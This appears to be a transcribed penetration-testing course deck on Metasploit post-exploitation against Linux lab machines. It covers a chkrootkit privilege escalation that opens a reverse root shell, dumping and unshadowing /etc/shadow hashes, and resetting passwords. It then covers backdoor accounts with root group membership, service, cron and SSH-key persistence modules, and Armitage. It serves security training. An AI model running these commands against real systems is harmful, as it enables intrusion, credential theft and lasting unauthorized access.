[*] Disk info stored in /root/.msf4/loot/20211126231320_Linux_PE_192.112.165.3_linux.enum.syste_797064.txt
[*] Logfiles stored in /root/.msf4/loot/20211126231320_Linux_PE_192.112.165.3_linux.enum.syste_910866.txt
[*] Setuid/setgid files stored in /root/.msf4/loot/20211126231320_Linux_PE_192.112.165.3_linux.enum.syste_227565.txt
```

**[3]**

```text
msf5 post(linux/gather/enum_system) > use post/linux/gather/checkcontainer
```

## PAGE 51

**[1]**

### Linux Privilege Escalation

- The privilege escalation techniques we can utilize will depend on the version of the Linux kernel running on the target system as well as the distribution release version.
- MSF offers very little in regards to Linux kernel exploit modules, however, in some cases, there may be an exploit module that can be utilized to exploit a vulnerable service or program in order to elevate our privileges.

**[2]**

```text
jackie:x:1000:1000:,,,:/home/jackie:/bin/bash
jackie@victim-1:~$ ps aux
USER    PID   %CPU %MEM  VSZ    RSS   TTY  STAT START  TIME  COMMAND
root      1   0.0  0.0   4624   768   ?    Ss   00:16  0:00  /bin/sh -c /usr/local/bin/start.sh
root      7   0.0  0.0   55204  20624 ?    S    00:16  0:00  /usr/bin/python /usr/bin/supervisord -n
root     12   0.0  0.0   28352  2572  ?    Ss   00:16  0:00  /usr/sbin/cron
root     22   0.0  0.0   72292  3208  ?    Ss   00:16  0:00  /usr/sbin/sshd
root     33   0.0  0.0   9916   2700  ?    S    00:17  0:00  /bin/bash /bin/check-down
root   2080   0.0  0.0   101548 7044  ?    Ss   00:21  0:00  sshd: jackie [priv]
jackie 2091   0.0  0.0   103848 5536  ?    S    00:21  0:00  sshd: jackie@notty
jackie 2092   0.0  0.0   18372  3076  ?    Ss   00:21  0:00  -bash
jackie 2505   0.0  0.0   18504  3536  ?    S    00:22  0:00  /bin/bash -i
jackie 2929   0.0  0.0   1140   1024  ?    S    00:23  0:00  /tmp/QWxar
jackie 2938   0.0  0.0   4624   776   ?    S    00:24  0:00  /bin/sh
jackie 2939   0.0  0.0   18504  3456  ?    S    00:24  0:00  /bin/bash -i
root   4579   0.0  0.0   4528   752   ?    S    00:27  0:00  sleep 60
jackie 4580   0.0  0.0   34396  2968  ?    R    00:27  0:00  ps aux

jackie@victim-1:~$ cat /bin/check-down
#!/bin/bash
while :
do
/usr/local/bin/chkrootkit/chkrootkit -x > /dev/null 2>&1
sleep 60
done
```

## PAGE 52

**[1]**

```text
chkrootkit -V
chkrootkit version 0.49
jackie@victim-1:~$ ^C
Terminate channel 1? [y/N] y

meterpreter >
Background session 2? [y/N]

msf5 auxiliary(scanner/ssh/ssh_login) > search chkrootkit

Matching Modules
================

   #  Name                           Disclosure Date  Rank    Check  Description
   -  ----                           ---------------  ----    -----  -----------
   0  exploit/unix/local/chkrootkit   2014-06-04       manual  Yes    Chkrootkit Local Privilege Escalation
```

**[2]**

```text
msf5 exploit(unix/local/chkrootkit) > exploit

[*] Started reverse TCP double handler on 192.124.219.2:4444
[!] Rooting depends on the crontab (this could take a while)
[*] Payload written to /tmp/update
[*] Waiting for chkrootkit to run via cron...
[*] Accepted the first client connection...
[*] Accepted the second client connection...
[*] Command: echo 11D5wg9247jbeNAVk;
[*] Writing to socket A
[*] Writing to socket B
[*] Reading from sockets...
[*] Reading from socket A
[*] A: "11D5wg9247jbeNAVk\r\n"
[*] Matching...
[*] B is input...
[*] Command shell session 3 opened (192.124.219.2:4444 -> 192.124.219.3:58238) at 2021-11-27 00:33:14 +0000
[+] Deleted /tmp/update

/bin/bash -i
bash: cannot set terminal process group (28): Inappropriate ioctl for device
bash: no job control in this shell
root@victim-1:~# whoami
whoami
```

`[screenshot ends here — the whoami output is below the visible area]`

**[3]**

### Dumping Hashes With Hashdump

- We can dump Linux user hashes with the hashdump post exploitation module.
- Linux password hashes are stored in the /etc/shadow file and can only be accessed by the root user or a user with root privileges.
- The hashdump module can be used to dump the user account hashes from the /etc/shadow file and can also be used to unshadow the hashes for password cracking with John the Ripper.

## PAGE 53

**[1]**

```text
meterpreter > hashdump
[-] Unknown command: hashdump.
meterpreter > sysinfo
Computer     : 192.101.173.3
OS           : Debian 8.11 (Linux 5.4.0-88-generic)
Architecture : x64
BuildTuple   : i486-linux-musl
Meterpreter  : x86/linux

meterpreter > getuid
Server username: uid=0, gid=0, euid=0, egid=0
meterpreter > shell
Process 39 created.
Channel 1 created.
```

**[2]**

```text
msf5 exploit(linux/samba/is_known_pipename) > use post/linux/gather/hashdump
msf5 post(linux/gather/hashdump) > show options

Module options (post/linux/gather/hashdump):

   Name     Current Setting  Required  Description
   ----     ---------------  --------  -----------
   SESSION                   yes       The session to run this module on.

msf5 post(linux/gather/hashdump) > set SESSION 3
SESSION => 3
msf5 post(linux/gather/hashdump) > run

[+] Unshadowed Password File: /root/.msf4/loot/20211127211029_hashdump_192.101.173.3_linux.hashes_079440.txt
[*] Post module execution completed
msf5 post(linux/gather/hashdump) > loot

Loot
====

host           service       type                  name  content     info                          path
----           -------       ----                  ----  -------     ----                          ----
192.101.173.3  linux.shadow  shadow.txt                  text/plain  Linux Password Shadow File    /root/.msf4/loot/20211127211028_hashdump_192.101.173.3_linux.shadow_465878.txt
192.101.173.3  linux.passwd  passwd.txt                  text/plain  Linux Passwd File             /root/.msf4/loot/20211127211028_hashdump_192.101.173.3_linux.passwd_734157.txt
192.101.173.3  linux.hashes  unshadowed_passwd.pwd       text/plain  Linux Unshadowed Password File  /root/.msf4/loot/20211127211029_hashdump_192.101.173.3_linux.hashes_079440.txt
```

`[each path wraps onto a second line in the console; the two halves are joined here]`

## PAGE 54

**[1]**

```text
root@victim-1:/tmp# passwd root
Enter new UNIX password: password123
Retype new UNIX password: password123
passwd: password updated successfully
root@victim-1:/tmp# useradd -m alexis -s /bin/bash
root@victim-1:/tmp# passwd alexis
Enter new UNIX password: password321
Retype new UNIX password: password321
passwd: password updated successfully
root@victim-1:/tmp# ^C
Terminate channel 5? [y/N] y
```

**[2]**

### Establishing Persistence On Linux

- Persistence consists of techniques that adversaries use to keep access to systems across restarts, changed credentials, and other interruptions that could cut off their access.
- Gaining an initial foothold is not enough, you need to setup and maintain persistent access to your targets.
- The persistence techniques we can utilize will depend on the target configuration.
- We can utilize various post exploitation persistence modules to ensure that we always have access to the target system.

## PAGE 55

**[1]**

```text
root@victim-1:~# useradd -m ftp -s /bin/bash
root@victim-1:~# passwd ftp
Enter new UNIX password: password123
Retype new UNIX password: password123
```

**[2]**

```text
sshd:x:104:65534::/run/sshd:/usr/sbin/nologin
jackie:x:1000:1000:,,,:/home/jackie:/bin/bash
ftp:x:1001:1001::/home/ftp:/bin/bash
root@victim-1:~# groups root
root : root
root@victim-1:~# usermod -aG root ftp
root@victim-1:~# groups ftp
```

**[3]**

`[this capture repeats the groups root / usermod -aG root ftp / groups ftp sequence from block [2], then continues]`

```text
root@victim-1:~# groups ftp
ftp : ftp root
root@victim-1:~# usermod -u 15 ftp
root@victim-1:~# cat /etc/passwd
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/var/run/ircd:/usr/sbin/nologin
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
_apt:x:100:65534::/nonexistent:/usr/sbin/nologin
systemd-network:x:101:102:systemd Network Management,,,:/run/systemd/netif:/usr/sbin/nologin
systemd-resolve:x:102:103:systemd Resolver,,,:/run/systemd/resolve:/usr/sbin/nologin
messagebus:x:103:105::/nonexistent:/usr/sbin/nologin
sshd:x:104:65534::/run/sshd:/usr/sbin/nologin
jackie:x:1000:1000:,,,:/home/jackie:/bin/bash
ftp:x:15:1001::/home/ftp:/bin/bash
```

## PAGE 56

**[1]**

```text
msf5 exploit(unix/local/chkrootkit) > search platform:linux persistence

Matching Modules
================

   #  Name                                                  Disclosure Date  Rank       Check  Description
   -  ----                                                  ---------------  ----       -----  -----------
   0  exploit/linux/local/apt_package_manager_persistence    1999-03-09       excellent  No     APT Package Manager Persistence
   1  exploit/linux/local/autostart_persistence              2006-02-13       excellent  No     Autostart Desktop Item Persistence
   2  exploit/linux/local/bash_profile_persistence           1989-06-08       normal     No     Bash Profile Persistence
   3  exploit/linux/local/cron_persistence                   1979-07-01       excellent  No     Cron Persistence
   4  exploit/linux/local/rc_local_persistence               1980-10-01       excellent  No     rc.local Persistence
   5  exploit/linux/local/service_persistence                1983-01-01       excellent  No     Service Persistence
   6  exploit/linux/local/yum_package_manager_persistence    2003-12-17       excellent  No     Yum Package Manager Persistence
   7  post/linux/manage/sshkey_persistence                                     excellent  No     SSH Key Persistence

msf5 exploit(unix/local/chkrootkit) > use exploit/linux/local/apt_package_manager_persistence
msf5 exploit(linux/local/apt_package_manager_persistence) > show options

Module options (exploit/linux/local/apt_package_manager_persistence):

   Name           Current Setting  Required  Description
   ----           ---------------  --------  -----------
   BACKDOOR_NAME                   no        Name of binary to write
   HOOKNAME                        no        Name of hook file to write
   SESSION                         yes       The session to run this module on.

Exploit target:

   Id  Name
   --  ----
   0   Automatic
```

## PAGE 57

**[1]**

```text
[-] Exploit failed: A payload has not been selected.
[*] Exploit completed, but no session was created.

msf5 exploit(linux/local/service_persistence) > set payload cmd/unix/
set payload cmd/unix/bind_netcat  set payload cmd/unix/reverse_python  set payload cmd/unix/reverse_netcat  set payload cmd/unix/reverse_python_ssl
msf5 exploit(linux/local/service_persistence) > set payload cmd/unix/reverse_python
payload => cmd/unix/reverse_python

msf5 exploit(linux/local/service_persistence) > show options

Module options (exploit/linux/local/service_persistence):

   Name        Current Setting  Required  Description
   ----        ---------------  --------  -----------
   SERVICE                      no        Name of service to create
   SESSION     4                yes       The session to run this module on.
   SHELLPATH   /usr/local/bin   yes       Writable path to put our shell
   SHELL_NAME                   no        Name of shell file to write

Payload options (cmd/unix/reverse_python):

   Name   Current Setting  Required  Description
   ----   ---------------  --------  -----------
   LHOST                   yes       The listen address (an interface may be specified)
   LPORT  4444             yes       The listen port
   SHELL  /bin/bash        yes       The system shell to use.

Exploit target:

   Id  Name
   --  ----
   0   Auto
```

## PAGE 58

**[1]**

```text
msf5 post(linux/manage/sshkey_persistence) > set CREATESSHFOLDER true
CREATESSHFOLDER => true

msf5 post(linux/manage/sshkey_persistence) > set SESSION 4
SESSION => 4

msf5 post(linux/manage/sshkey_persistence) > info

       Name: SSH Key Persistence
     Module: post/linux/manage/sshkey_persistence
   Platform: Linux
       Arch:
       Rank: Excellent

Provided by:
    h00die <mike@shorebreaksecurity.com>

Compatible session types:
    Meterpreter
    Shell

Basic options:

  Name             Current Setting       Required  Description
  ----             ---------------       --------  -----------
  CREATESSHFOLDER  true                  yes       If no .ssh folder is found, create it for a user
  PUBKEY                                 no        Public Key File to use. (Default: Create a new one)
  SESSION          4                     yes       The session to run this module on.
  SSHD_CONFIG      /etc/ssh/sshd_config  yes       sshd_config file
  USERNAME                               no        User to add SSH key to (Default: all users on box)

Description:
  This module will add an SSH key to a specified user (or all), to
  allow remote login via SSH at any time.
```

**[2]**

### Armitage

- Armitage provides you with the following functionality:
  - Visualizes targets
  - Automate port scanning
  - Automate exploitation
  - Automate post exploitation
- Armitage requires the Metasploit Framework database and the Metasploit backend services to be enabled and running in order to function correctly.
- Armitage comes pre-packaged with Kali Linux and other penetration testing distributions.

## PAGE 59

**[1]**

### Armitage

- Armitage is a free Java based GUI front-end for the Metasploit Framework developed by Raphael Mudge and is used to simplify network discovery, exploitation and post exploitation.

`[Armitage GUI — left pane lists exploit modules (ms04_011_lsass, ms04_031_netdde, ms05_039_pnp, ms06_025_rasmans_reg, ms06_025_rras, ms06_040_netapi, ms06_066_nwapi, ms06_066_nwwks, ms06_070_wkssvc, ms07_029_msdns_zonename, ms08_067_netapi, ms09_050_smb2_negotiate_func_index, ms10_061_spoolss, netidentity_xlerpcpipe, psexec, smb_relay, timbuktu_plughntcommand_bof, smtp, ssh); graph pane shows five compromised hosts — 192.168.1.201, 192.168.1.203, 192.168.1.204, 192.168.1.205, 192.168.1.206 — with NT AUTHORITY\SYSTEM labels including XEN-XP-PATCHED and XEN-2K3-FUZZ; bottom pane is a credentials table for 192.168.1.201 listing Administrator, Guest, HelpAssistant, SUPPORT_388945a0 and victim with truncated NTLM hashes]`
